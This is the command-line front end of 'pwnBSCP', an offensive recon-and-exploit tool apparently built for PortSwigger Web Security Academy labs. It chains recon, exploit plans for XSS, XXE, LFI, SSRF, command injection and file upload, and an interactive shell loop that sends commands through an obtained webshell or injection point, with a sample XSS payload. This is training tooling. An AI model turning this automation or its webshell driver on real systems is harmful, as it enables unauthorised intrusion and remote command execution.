from __future__ import annotations

import argparse
from shlex import quote as shell_quote
import sys

import requests
try:
    from termcolor import colored
except ModuleNotFoundError:
    def colored(text: str, *_args, **_kwargs) -> str:
        return text

from . import __version__
from .client import LabClient
from .exploit import build_plans, execute_plans, run_stock_cmdi_command, run_upload_webshell_command
from .knowledge import payload_hints_for_category, stage_for_category
from .models import ExploitPlan, ExploitResult, Finding, MotifHint, ReconState
from .motifs import build_motif_hints
from .reporting import write_report_json
from .recon import run_recon

QUICK_ACTION_ALIASES = {
    "menu": None,
    "scan": None,
    "recon": None,
    "auto": None,
    "content": "recon",
    "content-discovery": "recon",
    "dom-xss": "xss",
    "xss": "xss",
    "cache": "web-cache-poisoning",
    "web-cache": "web-cache-poisoning",
    "web-cache-poison": "web-cache-poisoning",
    "host-header": "host-header",
    "smuggling": "request-smuggling",
    "request-smuggling": "request-smuggling",
    "bruteforce": "brute-force",
    "brute-force": "brute-force",
    "auth": "auth",
    "csrf": "csrf",
    "password-reset": "password-reset",
    "sqli": "sqli",
    "jwt": "jwt",
    "prototype-pollution": "prototype-pollution",
    "api": "api",
    "graphql": "graphql",
    "access-control": "access-control",
    "cors": "cors",
    "xxe": "xxe",
    "ssrf": "ssrf",
    "ssti": "ssti",
    "sspp": "sspp",
    "lfi": "lfi",
    "upload": "upload",
    "deserialization": "deserialization",
    "cmdi": "cmdi",
    "os-command-injection": "cmdi",
    "exploit-server": "exploit-server",
}
QUICK_ACTIONS = set(QUICK_ACTION_ALIASES)
IMPLEMENTED_EXPLOIT_CATEGORIES = {
    "auth",
    "access-control",
    "xss",
    "xxe",
    "lfi",
    "ssrf",
    "cmdi",
    "upload",
    "exploit-server",
}

VULN_TAXONOMY = [
    (
        "FOOTHOLD - Stage 1",
        [
            ("content-discovery", "Content Discovery", "scan/recon"),
            ("dom-xss", "DOM-XSS", "xss"),
            ("xss", "XSS Cross Site Scripting", "xss"),
            ("web-cache-poison", "Web Cache Poison", "web-cache-poisoning"),
            ("host-header", "Host Headers", "host-header"),
            ("request-smuggling", "HTTP Request Smuggling", "request-smuggling"),
            ("bruteforce", "Brute force", "brute-force"),
            ("auth", "Authentication", "auth"),
        ],
    ),
    (
        "PRIVILEGE ESCALATION - Stage 2",
        [
            ("csrf", "CSRF - Account Takeover", "csrf"),
            ("password-reset", "Password Reset", "password-reset"),
            ("sqli", "SQLi - SQL Injection", "sqli"),
            ("jwt", "JWT - JSON Web Tokens", "jwt"),
            ("prototype-pollution", "Prototype pollution", "prototype-pollution"),
            ("api", "API Testing", "api"),
            ("access-control", "Access Control", "access-control"),
            ("graphql", "GraphQL API Endpoints", "graphql"),
            ("cors", "CORS - Cross-origin resource sharing", "cors"),
        ],
    ),
    (
        "DATA EXFILTRATION - Stage 3",
        [
            ("xxe", "XXE - XML entities & Injections", "xxe"),
            ("ssrf", "SSRF - Server side request forgery", "ssrf"),
            ("ssti", "SSTI - Server side template injection", "ssti"),
            ("sspp", "SSPP - Server Side Prototype Pollution", "sspp"),
            ("lfi", "LFI - File path traversal", "lfi"),
            ("upload", "File Uploads", "upload"),
            ("deserialization", "Deserialization", "deserialization"),
            ("cmdi", "OS Command Injection", "cmdi"),
        ],
    ),
]

CATEGORY_HELP = """\
Quick actions:
  scan              same as --mode suggest
  menu              interactive menu wizard
  recon             same as --mode recon
  content           content discovery/recon
  upload            exploit upload with --active
  xss               exploit xss with --active
  dom-xss           alias for xss
  ssrf              exploit ssrf with --active
  lfi               exploit lfi with --active
  cmdi              exploit cmdi with --active
  exploit-server    exploit-server helper with --active
  bruteforce        detect brute-force surface only
  password-reset    detect reset flow only
  jwt               detect JWT/JWKS only
  api/graphql/ssti/sspp  detect-only shortcuts
  auto              same as --mode autopwn-lab --active

Use --list to print full 3-stage vuln map and supported aliases.

Proxy helpers:
  --burp                 auto-try Burp on 127.0.0.1, localhost, then WSL gateway
  --proxy-url URL        force proxy URL, e.g. http://127.0.0.1:8080

--category accepts exploit categories or exact plan ids:

Categories:
  auth              account details follow-up
  access-control    admin surface follow-up
  xss               search/comment XSS probes
  xxe               stock-check XML external entity file-read probe
  lfi               image path traversal read
  ssrf              stock-check SSRF probe
  cmdi              reflected stock-check + blind feedback command injection probes
  upload            authenticated file upload/RCE probe
  exploit-server    PortSwigger exploit server store/deliver helper

Plan ids:
  account-details-followup
  admin-panel-followup
  search-marker
  path-traversal-read
  ssrf-stock-probe
  xxe-stock-read
  stock-cmdi-probe
  comment-marker
  feedback-oast-cmdi
  file-upload-probe
  exploit-server-publish
"""


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="pwnbscp.py",
        usage="%(prog)s [action] [lab_id] [options]",
        description="pwnBSCP recon + exploit framework with lab-only guardrails.",
        epilog=CATEGORY_HELP,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument(
        "action_or_lab",
        nargs="?",
        metavar="action|lab_id",
        help="Shortcut action or lab id. Example: pwnbscp.py upload <labid>",
    )
    parser.add_argument("lab_id_pos", nargs="?", metavar="lab_id", help="Lab id when first positional is an action")
    parser.add_argument("--id", "-i", dest="lab_id", help="32-char Web Security Academy lab id")
    parser.add_argument(
        "--mode",
        choices=["recon", "suggest", "exploit", "autopwn-lab"],
        default="suggest",
        help="Execution mode",
    )
    parser.add_argument("--category", help="Exploit category or specific plan id for exploit mode")
    parser.add_argument("--username", "-u", help="Custom username for login")
    parser.add_argument("--password", "-p", help="Custom password for login")
    parser.add_argument(
        "--burp",
        "-b",
        action="store_true",
        help="Route traffic through Burp. Auto-tries 127.0.0.1:8080, localhost:8080, then WSL gateway",
    )
    parser.add_argument(
        "--proxy-url",
        "--proxy",
        dest="proxy_url",
        help="Explicit proxy URL, e.g. http://127.0.0.1:8080",
    )
    parser.add_argument(
        "--active",
        action="store_true",
        help="Permit state-changing exploit steps. Without this flag, mutating plans stay dry-run.",
    )
    parser.add_argument("--oast-domain", help="Out-of-band interaction domain, ideally a Burp Collaborator payload")
    parser.add_argument("--cmd", default="id", help="Command to run through confirmed RCE webshell probes")
    parser.add_argument("--exploit-file", default="/exploit", help="Exploit-server response path to store")
    parser.add_argument("--exploit-server-url", help="Manual PortSwigger exploit-server URL when recon cannot find the link")
    parser.add_argument("--exploit-head", help="Raw exploit-server response headers")
    parser.add_argument("--exploit-body", help="Raw exploit-server response body")
    parser.add_argument("--deliver-exploit", action="store_true", help="Deliver stored exploit-server response to victim")
    parser.add_argument("--timeout", type=int, default=10, help="Per-request timeout in seconds")
    parser.add_argument("--report-json", help="Write machine-readable report JSON to this path")
    parser.add_argument("--list", action="store_true", help="List supported vuln aliases, stages, categories, and plan ids")
    parser.add_argument("--menu", action="store_true", help="Open interactive menu wizard")
    parser.add_argument("--quiet-progress", action="store_true", help="Hide live progress lines during scan/exploit")
    return parser


def _format_taxonomy() -> str:
    lines = ["Supported vuln map:"]
    for stage, items in VULN_TAXONOMY:
        lines.append("")
        lines.append(stage)
        for alias, title, category in items:
            lines.append(f"  {alias:<22} {category:<22} {title}")
    lines.append("")
    lines.append("Implemented exploit categories today:")
    for category in ["auth", "access-control", "xss", "xxe", "lfi", "ssrf", "cmdi", "upload", "exploit-server"]:
        lines.append(f"  {category}")
    lines.append("")
    lines.append("Detector-only / planned categories may still appear in scan findings:")
    for category in [
        "brute-force",
        "web-cache-poisoning",
        "request-smuggling",
        "password-reset",
        "sqli",
        "jwt",
        "xxe",
        "prototype-pollution",
        "cors",
        "deserialization",
        "host-header",
        "csrf",
        "api",
        "graphql",
        "ssti",
        "sspp",
    ]:
        lines.append(f"  {category}")
    return "\n".join(lines)


def _normalize_short_args(args: argparse.Namespace, parser: argparse.ArgumentParser) -> None:
    if args.action_or_lab == "menu":
        args.action = "menu"
        return
    if args.action_or_lab in QUICK_ACTIONS:
        args.action = args.action_or_lab
        if not args.lab_id:
            args.lab_id = args.lab_id_pos
    else:
        args.action = None
        if not args.lab_id:
            args.lab_id = args.action_or_lab

    if not args.lab_id:
        parser.error("lab id is required. Use: pwnbscp.py scan <labid> or pwnbscp.py --id <labid>")


def _apply_action_shortcut(args: argparse.Namespace) -> None:
    if not args.action:
        return
    if args.action == "menu":
        return
    if args.action == "scan":
        args.mode = "suggest"
        return
    if args.action == "recon":
        args.mode = "recon"
        return
    if args.action == "auto":
        args.mode = "autopwn-lab"
        args.active = True
        return

    category = QUICK_ACTION_ALIASES.get(args.action) or args.action
    args.category = category
    if category not in IMPLEMENTED_EXPLOIT_CATEGORIES:
        args.mode = "suggest"
        args.active = False
        return
    args.mode = "exploit"
    args.active = True


def _make_progress(enabled: bool):
    if not enabled:
        return None

    def report(message: str) -> None:
        print(colored(f"[*] {message}", "cyan"))

    return report


def _print_banner() -> None:
    print(f"pwnBSCP v{__version__}")
    print("Recon -> suggest -> exploit")


def _apply_manual_exploit_server(
    client: LabClient,
    findings: list[Finding],
    state: ReconState,
    exploit_server_url: str | None,
) -> None:
    if not exploit_server_url:
        return
    state.exploit_server_url = exploit_server_url.rstrip("/")
    client.register_allowed_host_from_url(state.exploit_server_url)
    if any(finding.finding_id == "exploit-server" for finding in findings):
        return
    findings.append(
        Finding(
            finding_id="exploit-server",
            category="lab",
            title="Exploit server provided manually",
            confidence="high",
            evidence=[state.exploit_server_url],
        )
    )


def _print_findings(findings: list[Finding], state: ReconState) -> None:
    print("\n[*] Findings")
    if not findings:
        print(colored("[-] No findings collected.", "red"))
        return

    for finding in findings:
        stage = stage_for_category(finding.category)
        print(colored(f"[+] {stage} | {finding.category} | {finding.confidence} | {finding.title}", "green"))
        for evidence in finding.evidence:
            print(f"    {evidence}")

    print("\n[*] State")
    print(f"logged_in={state.logged_in}")
    if state.username:
        print(f"username={state.username}")
    if state.admin_paths:
        print(f"admin_paths={', '.join(state.admin_paths)}")
    if state.comment_page_path:
        print(f"comment_page={state.comment_page_path}")
    if state.upload_action:
        print(f"upload_action={state.upload_action}")
        print(f"upload_field={state.upload_field}")
    if state.exploit_server_url:
        print(f"exploit_server={state.exploit_server_url}")
    print(f"lab_solved={state.lab_solved}")


def _print_plans(plans: list[ExploitPlan]) -> None:
    print("\n[*] Plans")
    if not plans:
        print(colored("[-] No follow-up plans derived from current findings.", "red"))
        return

    for plan in plans:
        mode = "active" if plan.requires_active else "read-only"
        stage = stage_for_category(plan.category)
        print(colored(f"[+] {plan.plan_id} [{stage} | {plan.category}] ({mode})", "cyan"))
        print(f"    {plan.summary}")


def _print_motif_hints(hints: list[MotifHint]) -> None:
    print("\n[*] Motif Queue")
    if not hints:
        print(colored("[-] No extra PortSwigger-style hotspot motifs surfaced beyond direct findings.", "red"))
        return

    for hint in hints:
        stage = stage_for_category(hint.category)
        print(colored(f"[+] {stage} | {hint.category} | score={hint.score} | {hint.confidence}", "yellow"))
        for reason in hint.reasons:
            print(f"    why: {reason}")
        for surface in hint.surfaces:
            print(f"    surface: {surface}")
        for probe in hint.probes:
            print(f"    next: {probe}")


def _print_results(results: list[ExploitResult]) -> None:
    print("\n[*] Results")
    if not results:
        print(colored("[-] No plans executed.", "red"))
        return

    palette = {
        "success": "green",
        "partial": "yellow",
        "dry-run": "cyan",
        "skipped": "yellow",
        "failed": "red",
    }
    for result in results:
        stage = stage_for_category(result.category)
        print(colored(f"[+] {result.plan_id} [{stage} | {result.category}] -> {result.status}", palette.get(result.status, "white")))
        print(f"    {result.summary}")
        for evidence in result.evidence:
            print(f"    {evidence}")


def _find_shell_spec(results: list[ExploitResult]) -> dict[str, object] | None:
    for result in results:
        shell_spec = result.artifacts.get("shell_spec") or result.artifacts.get("cmd_shell")
        if isinstance(shell_spec, dict):
            return shell_spec
    return None


def _resolve_history_command(raw_command: str, history: list[str]) -> str | None:
    if not raw_command.startswith("!"):
        return raw_command
    try:
        index = int(raw_command[1:])
    except ValueError:
        return None
    if index < 1 or index > len(history):
        return None
    return history[index - 1]


def _wrap_shell_command(command: str, cwd: str) -> str:
    if not cwd or cwd == ".":
        return command
    return f"cd {shell_quote(cwd)} && {command}"


def _quote_cd_target(target: str) -> str:
    if not target or target == "~":
        return "$HOME"
    if target.startswith("~/"):
        suffix = target[2:]
        return f"$HOME/{shell_quote(suffix)}"
    return shell_quote(target)


def _run_interactive_shell_command(client: LabClient, shell_spec: dict[str, object], command: str) -> ExploitResult:
    shell_type = str(shell_spec.get("shell_type") or "")
    if shell_type == "stock-cmdi":
        return run_stock_cmdi_command(client, shell_spec, command)
    if shell_type == "upload-webshell":
        return run_upload_webshell_command(client, shell_spec, command)
    return ExploitResult(
        plan_id="interactive-shell",
        category="cmdi",
        status="failed",
        summary=f"Unsupported shell type: {shell_type or '<unknown>'}",
    )


def _maybe_open_interactive_shell(client: LabClient, results: list[ExploitResult]) -> None:
    shell_spec = _find_shell_spec(results)
    if shell_spec is None:
        return
    if not sys.stdin.isatty() or not sys.stdout.isatty():
        print(colored("[*] Interactive shell available. Re-run in a TTY to use it.", "yellow"))
        return

    prompt_name = str(shell_spec.get("prompt") or "shell")
    print(colored(f"\n[*] Interactive {prompt_name} shell ready.", "yellow"))
    if shell_spec.get("action"):
        print(f"    action={shell_spec.get('action')}")
    if shell_spec.get("field"):
        print(f"    field={shell_spec.get('field')}")
    if shell_spec.get("template"):
        print(f"    template={shell_spec.get('template')}")
    if shell_spec.get("php_path"):
        print(f"    path={shell_spec.get('php_path')}")
    print("    builtins: history, !n, pwd, cd <dir>, exit")

    cwd = "."
    history: list[str] = []
    while True:
        try:
            raw_command = input(f"{prompt_name}:{cwd}$ ").strip()
        except KeyboardInterrupt:
            print()
            return
        except EOFError:
            print()
            return

        if not raw_command:
            continue
        if raw_command.lower() in {"exit", "quit"}:
            return
        if raw_command == "history":
            if not history:
                print("[empty]")
                continue
            for index, entry in enumerate(history, start=1):
                print(f"{index:>3}  {entry}")
            continue

        resolved_command = _resolve_history_command(raw_command, history)
        if resolved_command is None:
            print(colored("[!] Invalid history reference.", "red"))
            continue
        if resolved_command != raw_command:
            print(resolved_command)
        history.append(resolved_command)

        if resolved_command == "pwd":
            final_command = _wrap_shell_command("pwd", cwd)
            result = _run_interactive_shell_command(client, shell_spec, final_command)
            if result.status == "success":
                output = str(result.artifacts.get("output", "")).strip()
                if output:
                    cwd = output.splitlines()[-1].strip() or cwd
                    print(output)
                else:
                    print(cwd)
                continue
            print(colored(f"[!] {result.summary}", "red" if result.status == "failed" else "yellow"))
            continue

        if resolved_command == "cd" or resolved_command.startswith("cd "):
            target = resolved_command[2:].strip()
            final_command = _wrap_shell_command(f"cd {_quote_cd_target(target)} && pwd", cwd)
            result = _run_interactive_shell_command(client, shell_spec, final_command)
            if result.status == "success":
                output = str(result.artifacts.get("output", "")).strip()
                if output:
                    cwd = output.splitlines()[-1].strip() or cwd
                    print(cwd)
                else:
                    print(colored("[!] Empty cwd response.", "yellow"))
                continue
            print(colored(f"[!] {result.summary}", "red" if result.status == "failed" else "yellow"))
            preview_lines = [line for line in result.evidence if line.startswith("preview=")]
            if preview_lines:
                print(f"    {preview_lines[-1]}")
            continue

        final_command = _wrap_shell_command(resolved_command, cwd)
        result = _run_interactive_shell_command(client, shell_spec, final_command)
        if result.status == "success":
            output = str(result.artifacts.get("output", ""))
            print(output if output else "[no output]")
            continue

        print(colored(f"[!] {result.summary}", "red" if result.status == "failed" else "yellow"))
        preview_lines = [line for line in result.evidence if line.startswith("preview=")]
        if preview_lines:
            print(f"    {preview_lines[-1]}")


def _print_payload_hints(findings: list[Finding], plans: list[ExploitPlan], motif_hints: list[MotifHint]) -> None:
    categories = []
    seen: set[str] = set()
    for category in [
        *(finding.category for finding in findings),
        *(plan.category for plan in plans),
        *(hint.category for hint in motif_hints),
    ]:
        if category in seen:
            continue
        seen.add(category)
        hints = payload_hints_for_category(category)
        if hints:
            categories.append((category, hints[:5]))

    if not categories:
        return

    print("\n[*] Payload Hints")
    for category, hints in categories:
        stage = stage_for_category(category)
        print(colored(f"[+] {stage} | {category}", "magenta"))
        for hint in hints:
            print(f"    {hint}")


def _maybe_write_report(
    args: argparse.Namespace,
    findings: list[Finding],
    motif_hints: list[MotifHint],
    state: ReconState,
    plans: list[ExploitPlan],
    results: list[ExploitResult],
) -> None:
    if not args.report_json:
        return
    report_path = write_report_json(
        path=args.report_json,
        lab_id=args.lab_id,
        mode=args.mode,
        active=args.active,
        findings=findings,
        motif_hints=motif_hints,
        state=state,
        plans=plans,
        results=results,
    )
    print(colored(f"[*] JSON report written to {report_path}", "cyan"))


MENU_ACTIONS = [
    ("scan", "Scan + suggest, safe default"),
    ("recon", "Recon only, safe"),
    ("upload", "File upload / RCE webshell"),
    ("xss", "XSS / DOM-XSS"),
    ("ssrf", "SSRF"),
    ("lfi", "LFI / path traversal"),
    ("cmdi", "OS command injection"),
    ("exploit-server", "PortSwigger exploit server"),
    ("auto", "Autopwn lab, active"),
    ("sqli", "SQLi detector focus"),
    ("graphql", "GraphQL detector focus"),
    ("jwt", "JWT detector focus"),
    ("sspp", "SSPP detector focus"),
    ("ssti", "SSTI detector focus"),
]


def _prompt(text: str, default: str | None = None) -> str:
    suffix = f" [{default}]" if default is not None else ""
    value = input(f"{text}{suffix}: ").strip()
    if value:
        return value
    return default or ""


def _prompt_bool(text: str, default: bool = False) -> bool:
    suffix = "Y/n" if default else "y/N"
    value = input(f"{text} [{suffix}]: ").strip().lower()
    if not value:
        return default
    return value in {"y", "yes", "1", "true", "t"}


def _prompt_int(text: str, default: int) -> int:
    while True:
        value = _prompt(text, str(default))
        try:
            return int(value)
        except ValueError:
            print(colored("[!] Need integer.", "red"))


def _prompt_action() -> str:
    print("\n[*] Menu")
    for index, (action, title) in enumerate(MENU_ACTIONS, start=1):
        print(f"{index:>2}. {action:<15} {title}")

    while True:
        raw = _prompt("Choose action", "1")
        if raw in QUICK_ACTIONS and raw != "menu":
            return raw
        try:
            index = int(raw)
        except ValueError:
            print(colored("[!] Choose number or action name.", "red"))
            continue
        if 1 <= index <= len(MENU_ACTIONS):
            return MENU_ACTIONS[index - 1][0]
        print(colored("[!] Choice out of range.", "red"))


def _build_menu_args(parser: argparse.ArgumentParser) -> argparse.Namespace:
    action = _prompt_action()
    lab_id = _prompt("Lab id").strip()
    while not lab_id:
        lab_id = _prompt("Lab id").strip()

    args = parser.parse_args([action, lab_id])
    _normalize_short_args(args, parser)
    _apply_action_shortcut(args)

    username = _prompt("Username ('-' skip)", "wiener")
    if username == "-":
        args.username = None
        args.password = None
    else:
        args.username = username
        args.password = _prompt("Password", "peter")

    args.burp = _prompt_bool("Use proxy/Burp", False)
    if args.burp:
        args.proxy_url = _prompt("Proxy URL (blank auto-detect)", "") or None
    args.timeout = _prompt_int("Timeout seconds", args.timeout)
    args.quiet_progress = _prompt_bool("Hide progress lines", False)
    report = _prompt("JSON report path (blank skip)", "")
    args.report_json = report or None

    if args.category == "upload":
        args.cmd = _prompt("RCE command", args.cmd)

    if args.category == "cmdi":
        args.oast_domain = _prompt("OAST domain (blank skip)", "") or None

    if args.category == "exploit-server":
        args.exploit_server_url = _prompt("Exploit server URL (blank auto-detect)", "") or None
        args.exploit_file = _prompt("Exploit path", args.exploit_file)
        args.exploit_body = _prompt("Exploit body", args.exploit_body or "<script>alert(1)</script>")
        args.exploit_head = _prompt("Exploit headers (blank default)", "") or None
        args.deliver_exploit = _prompt_bool("Deliver to victim", False)

    if args.mode in {"exploit", "autopwn-lab"}:
        args.active = _prompt_bool("Allow active/state-changing exploit steps", args.active)

    return args


def _run_configured(args: argparse.Namespace, parser: argparse.ArgumentParser) -> int:
    if bool(args.username) ^ bool(args.password):
        parser.error("--username and --password must be provided together")
    if args.mode == "exploit" and not args.category:
        parser.error("--category is required in exploit mode")
    if args.proxy_url and not args.burp:
        args.burp = True

    client: LabClient | None = None
    _print_banner()
    if args.active:
        print(colored("[*] Active mode enabled. State-changing exploit plans may run.", "yellow"))
    else:
        print(colored("[*] Safe mode enabled. State-changing exploit plans remain dry-run.", "yellow"))

    try:
        progress = _make_progress(not args.quiet_progress)
        client = LabClient(args.lab_id, burp=args.burp, timeout=args.timeout, proxy_url=args.proxy_url)
        if client.proxy_url:
            print(colored(f"[*] Proxy enabled: {client.proxy_url}", "yellow"))
        findings, state = run_recon(
            client,
            username=args.username,
            password=args.password,
            report=progress,
        )
        _apply_manual_exploit_server(client, findings, state, args.exploit_server_url)
        motif_hints = build_motif_hints(findings, state)
        plans = build_plans(state)
        results: list[ExploitResult] = []

        _print_findings(findings, state)
        _print_motif_hints(motif_hints)

        if args.mode == "recon":
            _print_payload_hints(findings, plans, motif_hints)
            _maybe_write_report(args, findings, motif_hints, state, plans, results)
            return 0

        _print_plans(plans)
        _print_payload_hints(findings, plans, motif_hints)

        if args.mode == "suggest":
            _maybe_write_report(args, findings, motif_hints, state, plans, results)
            return 0

        if args.mode == "exploit":
            results = execute_plans(
                client,
                state,
                plans,
                category=args.category,
                active=args.active,
                oast_domain=args.oast_domain,
                command=args.cmd,
                exploit_file=args.exploit_file,
                exploit_head=args.exploit_head,
                exploit_body=args.exploit_body,
                deliver_exploit=args.deliver_exploit,
                report=progress,
            )
            _print_results(results)
            _maybe_open_interactive_shell(client, results)
            _maybe_write_report(args, findings, motif_hints, state, plans, results)
            return 0

        results = execute_plans(
            client,
            state,
            plans,
            active=args.active,
            oast_domain=args.oast_domain,
            command=args.cmd,
            exploit_file=args.exploit_file,
            exploit_head=args.exploit_head,
            exploit_body=args.exploit_body,
            deliver_exploit=args.deliver_exploit,
            report=progress,
        )
        _print_results(results)
        _maybe_open_interactive_shell(client, results)
        _maybe_write_report(args, findings, motif_hints, state, plans, results)
        return 0

    except ValueError as exc:
        print(colored(f"[!] {exc}", "red"))
        return 1
    except RuntimeError as exc:
        print(colored(f"[!] {exc}", "red"))
        return 1
    except requests.RequestException as exc:
        if client and client.proxy_url:
            print(colored(f"[!] Request failed via proxy {client.proxy_url}: {exc}", "red"))
            return 1
        print(colored(f"[!] Request failed: {exc}", "red"))
        return 1


def _run_menu(parser: argparse.ArgumentParser) -> int:
    try:
        args = _build_menu_args(parser)
    except KeyboardInterrupt:
        print("\nBye.")
        return 130
    return _run_configured(args, parser)


def main() -> int:
    parser = build_parser()
    args = parser.parse_args()
    if args.list:
        print(_format_taxonomy())
        return 0
    no_cli_args = len(sys.argv) == 1
    if args.menu or args.action_or_lab == "menu" or no_cli_args:
        return _run_menu(parser)
    _normalize_short_args(args, parser)
    _apply_action_shortcut(args)
    return _run_configured(args, parser)
